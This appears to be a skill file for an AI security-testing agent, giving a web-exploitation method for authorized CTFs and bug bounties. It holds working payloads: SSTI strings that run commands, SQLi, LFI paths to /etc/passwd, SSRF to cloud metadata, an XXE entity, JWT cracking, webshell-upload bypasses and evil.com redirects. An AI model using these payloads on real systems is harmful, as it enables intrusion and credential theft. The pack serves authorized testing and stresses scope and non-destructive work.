---
name: ctf-web
description: CTF web exploitation: recon, auth/session bugs, IDOR, SSRF, XSS, SQLi/SSTI/LFI, deserialization, and the toolkit to reach for (ffuf, feroxbuster, httpx, nuclei, sqlmap).
---

# CTF Web Exploitation

**When to use:** You have a web target in an authorized CTF (or an in-scope bounty asset) and need to go from "there's an HTTP service" to "I have the flag / proven impact."

**Scope & authorization:** Only against targets you are explicitly authorized to test — CTF boxes you were given, or assets inside a bug-bounty program's written scope. Stay on the in-scope host/port. Nothing destructive (no deleting data, no DoS, no mass-mutation of other users' records). Reach the target through Breacher's scope-checked tubes / SOCKS proxy / intercepting web proxy — never pivot to out-of-scope hosts, and never follow SSRF/redirect chains off-scope.

For depth on specific classes, cross-reference the sibling packs: **bounty-xss** (every XSS context + WAF bypass) and **bounty-injection** (SQL/NoSQL/command/template injection + sqlmap tuning).

---

## 1. Methodology checklist

1. **Fingerprint.** Identify server, framework, language, CMS, versions. `httpx` for titles/tech/status; look at headers, cookies (`PHPSESSID`, `JSESSIONID`, `connect.sid`, `csrftoken`), error pages, `/robots.txt`, `/sitemap.xml`, `/.well-known/`.
2. **Map the app.** Crawl links, forms, JS bundles. Pull endpoints and secrets out of JavaScript (API routes, keys, hidden params). Note every parameter — each is an injection candidate.
3. **Content/dir discovery.** `feroxbuster`/`ffuf`/`gobuster` for hidden paths, backups (`.bak`, `.old`, `~`, `.swp`), source leaks (`.git/`, `.env`, `index.php.bak`), admin panels, API versions.
4. **Parameter & vhost fuzzing.** `ffuf` for GET/POST params, headers, and vhosts (`Host:` fuzz) to reveal hidden functionality.
5. **Automated signal.** `nuclei` for known CVEs, misconfigs, exposures, default creds — then verify manually (don't trust a template blindly).
6. **Auth & session review.** Registration, login, password reset, JWT, OAuth, cookies. Look for weak session IDs, missing auth checks, privilege boundaries.
7. **Enumerate objects → IDOR.** Any numeric/UUID/encoded ID in URL or body: try neighboring values and other users' IDs.
8. **Test each class per surface:** SQLi, NoSQLi, XSS, SSTI, SSRF, LFI/path traversal, command injection, deserialization, open redirect, XXE, file-upload.
9. **Chain.** CTF flags often need two steps (e.g. LFI → RCE via log poisoning; SSRF → internal admin; IDOR → account takeover).
10. **Find the flag.** Common spots below (section 6).

---

## 2. Tools to reach for

Probe and fingerprint live hosts:
```bash
# Tech, title, status, redirects across a list or single host
httpx -u https://TARGET -title -tech-detect -status-code -server -follow-redirects
cat hosts.txt | httpx -title -tech-detect -status-code
```

Content / directory discovery:
```bash
feroxbuster -u https://TARGET -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,bak,zip,old -t 40
ffuf -u https://TARGET/FUZZ -w raft-medium-words.txt -mc 200,204,301,302,307,401,403 -e .php,.bak,.zip
gobuster dir -u https://TARGET -w common.txt -x php,html,txt
```

Parameter / vhost / value fuzzing with `ffuf` (filter by size/words/lines to kill noise):
```bash
# Hidden GET params
ffuf -u 'https://TARGET/page?FUZZ=1' -w burp-parameter-names.txt -fs 1234
# POST body fuzz
ffuf -u https://TARGET/login -X POST -d 'user=admin&pass=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -w rockyou.txt -fc 401
# Virtual hosts
ffuf -u https://TARGET -H 'Host: FUZZ.target.tld' -w subdomains.txt -fs 1234
```

Known-vuln / misconfig scanning:
```bash
nuclei -u https://TARGET -severity medium,high,critical
nuclei -u https://TARGET -tags cve,exposure,misconfig,default-login
```

Injection (hand off to **bounty-injection** for tuning):
```bash
sqlmap -u 'https://TARGET/item?id=1' --batch --level 3 --risk 2
```

Use the **intercepting web proxy** to capture a real authenticated request, then list and replay/mutate it — this is the fastest way to test IDOR, auth bypass, and parameter tampering with valid session state. For non-HTTP services (custom protocols, raw sockets) use the scope-checked tubes; for pivoting through the target's allowed network, the SOCKS proxy.

---

## 3. Recon & enumeration patterns

- **JS mining:** download every `*.js`, grep for `/api/`, `fetch(`, `axios`, `apiKey`, `secret`, `token`, `admin`, route tables (React/Vue/Angular). Hidden endpoints live here.
- **Source/VCS leak:** if `/.git/` is readable, dump it (`git-dumper` style: fetch `.git/HEAD`, `.git/config`, objects) and read source for creds and logic. `.env`, `config.php.bak`, `settings.py` are gold.
- **Backup/temp files:** fuzz `index.php` → `index.php~`, `index.php.bak`, `.index.php.swp`, `index.php.save`.
- **Error-based fingerprinting:** force 500s/stack traces; they leak framework, file paths (useful for LFI/SSTI), and DB type.
- **403/401 bypass:** try `//path`, `/path/`, `/path/.`, `/%2e/path`, header tricks (`X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-For: 127.0.0.1`), method swap (`GET`→`POST`/`HEAD`/`TRACE`), case changes.

---

## 4. Bug classes — worked patterns

### Auth & session
- **Weak/guessable creds:** `admin:admin`, defaults from nuclei `default-login`, creds found in source/JS.
- **JWT:** decode header/payload. Try `alg:none` (strip signature), `HS256` secret bruteforce (`john` with the JWT, or `hashcat`), key-confusion `RS256→HS256` using the public key as HMAC secret. Tamper `role`/`admin`/`sub` claims.
  ```bash
  # crack a weak HMAC JWT secret
  echo '<JWT>' > jwt.txt && john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
  ```
- **Session fixation / predictable IDs:** check if session token changes on login; check entropy.
- **Password reset:** host-header poisoning (reset link points to attacker host), token leakage, user-enumeration via differential responses/timing.
- **OAuth/SSO:** `redirect_uri` manipulation, `state` missing (CSRF), implicit-flow token leak.

### IDOR / broken access control
Capture an authenticated request in the proxy, then replay with another object ID:
```
GET /api/v1/orders/1001   ->  change to 1000, 1002, or another user's ID
GET /api/user?id=5        ->  id=1 (admin)
```
Also test: UUID guessing, base64/hex-encoded IDs (decode→increment→re-encode), mass-assignment (`"role":"user"`→`"role":"admin"` in JSON body), and horizontal→vertical escalation. Only read your own test accounts' siblings where the program allows — never dump other real users' PII.

### SSRF
Parameters taking a URL/host (`url=`, `next=`, `img=`, `webhook=`, `callback=`, `feed=`). Point them inward:
```
url=http://127.0.0.1:80/     url=http://localhost/admin
url=http://169.254.169.254/latest/meta-data/   # cloud metadata (IMDSv1)
url=http://[::1]/            url=http://2130706433/   # decimal IP for 127.0.0.1
```
Bypass filters: `http://127.0.0.1.nip.io`, DNS-rebinding, `http://attacker/redirect?to=http://127.0.0.1`, protocol smuggling (`gopher://` for internal Redis/HTTP). Confirm blind SSRF with a DNS/HTTP callout to a collaborator host. **Stay in scope** — do not pivot the SSRF to hosts outside authorization.

### XSS (see **bounty-xss** for full depth)
Find reflection/storage of input in HTML/attr/JS/URI contexts. Quick CTF probe: `"'><svg onload=alert(document.domain)>`. In CTFs the "victim" is often an admin bot that visits your injected URL — use it to exfiltrate the admin cookie/flag to your collaborator.

### SQLi (see **bounty-injection** for sqlmap depth)
Quick manual tells: `'` → error; `' OR '1'='1`; `1 AND 1=1` vs `1 AND 1=2` (boolean); `' UNION SELECT NULL--` (column count). Then:
```bash
sqlmap -u 'https://TARGET/item?id=1' --batch --dbs
sqlmap -r request.txt --batch --dump -T users   # from a saved proxy request
```

### SSTI (server-side template injection)
Probe with polyglot `${{<%[%'"}}%\` and `{{7*7}}` / `${7*7}` / `#{7*7}` / `<%= 7*7 %>`:
- `49` from `{{7*7}}` → Jinja2/Twig-style. Escalate Jinja2 → RCE:
  ```
  {{ cycler.__init__.__globals__.os.popen('id').read() }}
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag').read() }}
  ```
- `49` from `${7*7}` → FreeMarker/Velocity/Spring EL. FreeMarker RCE: `${"freemarker.template.utility.Execute"?new()("id")}`.
- Identify engine first (the polyglot's error or which expression evaluates), then use the engine-specific gadget.

### LFI / path traversal
Params like `file=`, `page=`, `template=`, `lang=`, `include=`:
```
?file=../../../../etc/passwd
?file=....//....//etc/passwd            # filter bypass
?file=php://filter/convert.base64-encode/resource=index.php   # read PHP source
?file=/etc/passwd%00                    # null byte (old PHP)
```
**LFI → RCE** chains: `php://filter` + chain (base64), log poisoning (inject PHP into User-Agent, include `/var/log/apache2/access.log`), `/proc/self/environ`, PHP session file inclusion, `data://`/`expect://` wrappers if enabled. Read the flag directly if it's on disk (`/flag`, `/flag.txt`, `/root/flag`).

### Deserialization
- **PHP:** parameter/cookie holding `O:8:"..."` or base64 of it → craft a POP gadget chain (phpggc-style) if a vulnerable class is in source. Read the source (from `.git`/backup leak) to find `__wakeup`/`__destruct` sinks.
- **Java:** `rO0` base64 prefix (serialized stream) or `aced0005` hex → ysoserial-style gadget if a vulnerable lib is present.
- **Python:** `pickle` sink → `__reduce__` RCE. **Node:** unsafe `node-serialize` (`_$$ND_FUNC$$_`).
- Confirm non-destructively first (sleep/DNS callout), then only run what proves RCE (e.g. `id`, read the flag) — nothing destructive.

### Other quick wins
- **Open redirect:** `?next=//evil.com`, `?url=https://evil.com` → useful to chain with OAuth/SSRF.
- **XXE:** XML input → `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>` then reference `&x;`. Blind XXE via external DTD + OOB.
- **File upload:** bypass extension filters (`.php.jpg`, `.phtml`, `.php5`, trailing dot/space, double extension, content-type spoof, magic-byte prefix) to drop a webshell; then browse to it.
- **CSRF:** state-changing request with no token / predictable token.

---

## 5. Chaining (CTF mindset)

Flags rarely sit behind one bug. Classic chains:
- LFI (`php://filter`) → read source → find deserialization/SQLi → RCE.
- SSRF → internal admin panel or cloud metadata → creds → login.
- IDOR → leak a reset token → account takeover → admin area → flag.
- XSS against the admin bot → steal admin cookie → authenticated action → flag.
- Weak JWT secret → forge admin token → protected endpoint.

Keep a running map of every endpoint, parameter, and hint; revisit after each new capability.

---

## 6. Finding the flag

- **On disk:** `/flag`, `/flag.txt`, `flag.php`, `/root/flag.txt`, `/home/*/flag`, web root files. Reach via LFI/RCE/path traversal.
- **In the DB:** a `flags`/`secrets` table, or an `admin` user's field — dump with SQLi.
- **In config/env:** `.env`, environment variables (`/proc/self/environ`, `printenv` via RCE), container env.
- **Behind auth/role:** admin-only page, hidden endpoint from JS, a feature unlocked by privilege escalation.
- **Format:** usually `FLAG{...}`, `CTF{...}`, or the event's prefix — grep for `{` in dumped content. Submit it; don't exfiltrate anything beyond the flag itself.

Keep PoCs minimal and non-destructive; evidence capture and reporting are a later stage (Stage 21).
